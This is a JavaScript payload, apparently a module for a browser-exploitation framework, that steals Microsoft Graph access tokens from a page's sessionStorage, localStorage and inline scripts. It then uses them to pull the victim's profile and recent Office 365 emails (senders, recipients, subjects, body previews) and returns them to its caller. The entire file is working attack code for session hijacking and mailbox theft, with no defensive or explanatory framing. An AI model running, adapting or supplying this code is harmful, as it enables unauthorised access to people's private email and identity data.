// Read Office 365 emails via Graph API token extraction
(async function(args, report) {
  var result = { emails: [], count: 0, user: null, token_source: null, timestamp: Date.now() };
  args = args || {};
  var emailCount = args.count || 50;
  var accessToken = null;

  function parseJwt(token) {
    try {
      var parts = token.split('.');
      if (parts.length !== 3) return null;
      var payload = parts[1].replace(/-/g, '+').replace(/_/g, '/');
      return JSON.parse(atob(payload));
    } catch(e) { return null; }
  }

  function isGraphToken(token) {
    var claims = parseJwt(token);
    if (!claims) return false;
    return claims.aud && (
      claims.aud.indexOf('graph.microsoft.com') !== -1 ||
      claims.aud === 'https://graph.microsoft.com' ||
      claims.aud === '00000003-0000-0000-c000-000000000000'
    );
  }

  function findTokenInStorage(storage, name) {
    try {
      for (var i = 0; i < storage.length; i++) {
        var key = storage.key(i);
        var value = storage.getItem(key);
        if (!value) continue;

        if (/^msal\./i.test(key) || /access.?token|graph\.microsoft/i.test(key)) {
          try {
            var parsed = JSON.parse(value);
            var token = parsed.secret || parsed.accessToken || parsed.access_token;
            if (token && isGraphToken(token)) {
              var claims = parseJwt(token);
              if (!claims.exp || claims.exp * 1000 > Date.now()) {
                accessToken = token;
                result.token_source = name + ':' + key;
                return true;
              }
            }
          } catch(e) {
            if (typeof value === 'string' && value.length > 100 && /^eyJ/.test(value) && isGraphToken(value)) {
              accessToken = value;
              result.token_source = name + ':' + key;
              return true;
            }
          }
        }
      }
    } catch(e) {}
    return false;
  }

  findTokenInStorage(sessionStorage, 'sessionStorage') ||
  findTokenInStorage(localStorage, 'localStorage');

  if (!accessToken) {
    try {
      var scripts = document.querySelectorAll('script');
      for (var s = 0; s < scripts.length; s++) {
        var text = scripts[s].textContent;
        if (!text) continue;
        var match = text.match(/["']?(access_?[Tt]oken|accessToken)["']?\s*[:=]\s*["'](eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)["']/);
        if (match && isGraphToken(match[2])) {
          accessToken = match[2];
          result.token_source = 'script';
          break;
        }
      }
    } catch(e) {}
  }

  if (!accessToken) {
    try {
      for (var i = 0; i < sessionStorage.length; i++) {
        var key = sessionStorage.key(i);
        var value = sessionStorage.getItem(key);
        if (!value || value.length < 100) continue;
        try {
          var parsed = JSON.parse(value);
          var candidates = [parsed.secret, parsed.accessToken, parsed.access_token, parsed.token];
          for (var c = 0; c < candidates.length; c++) {
            if (candidates[c] && typeof candidates[c] === 'string' && candidates[c].length > 100) {
              var claims = parseJwt(candidates[c]);
              if (claims && claims.scp && /mail/i.test(claims.scp)) {
                accessToken = candidates[c];
                result.token_source = 'sessionStorage:' + key + ':broad';
                break;
              }
            }
          }
          if (accessToken) break;
        } catch(e) {}
      }
    } catch(e) {}
  }

  if (!accessToken) {
    result.error = 'Could not find Graph API access token';
    return result;
  }

  async function graphRequest(path) {
    var resp = await fetch('https://graph.microsoft.com/v1.0' + path, {
      headers: { 'Authorization': 'Bearer ' + accessToken, 'Content-Type': 'application/json' }
    });
    if (!resp.ok) throw new Error('Graph API error: ' + resp.status);
    return resp.json();
  }

  try {
    var me = await graphRequest('/me');
    result.user = {
      displayName: me.displayName,
      mail: me.mail || me.userPrincipalName,
      id: me.id,
      jobTitle: me.jobTitle,
      officeLocation: me.officeLocation
    };
  } catch(e) {
    result.user = { error: e.message };
  }

  try {
    var messagesPath = '/me/messages?$top=' + emailCount + '&$orderby=receivedDateTime desc';
    messagesPath += '&$select=subject,from,toRecipients,receivedDateTime,bodyPreview,isRead,importance,hasAttachments';

    if (args.search) {
      messagesPath += '&$search="' + encodeURIComponent(args.search) + '"';
    }

    if (args.folder) {
      messagesPath = '/me/mailFolders/' + encodeURIComponent(args.folder) + '/messages?$top=' + emailCount;
      messagesPath += '&$orderby=receivedDateTime desc';
      messagesPath += '&$select=subject,from,toRecipients,receivedDateTime,bodyPreview,isRead,importance,hasAttachments';
    }

    var mailData = await graphRequest(messagesPath);
    if (mailData.value) {
      result.emails = mailData.value.map(function(msg) {
        return {
          subject: msg.subject,
          from: msg.from ? (msg.from.emailAddress || msg.from) : null,
          to: (msg.toRecipients || []).map(function(r) { return r.emailAddress || r; }),
          receivedDateTime: msg.receivedDateTime,
          bodyPreview: msg.bodyPreview ? msg.bodyPreview.substring(0, 500) : null,
          isRead: msg.isRead,
          importance: msg.importance,
          hasAttachments: msg.hasAttachments
        };
      });
      result.count = result.emails.length;
    }
  } catch(e) {
    result.error = 'Failed to fetch emails: ' + e.message;
  }

  return result;
})
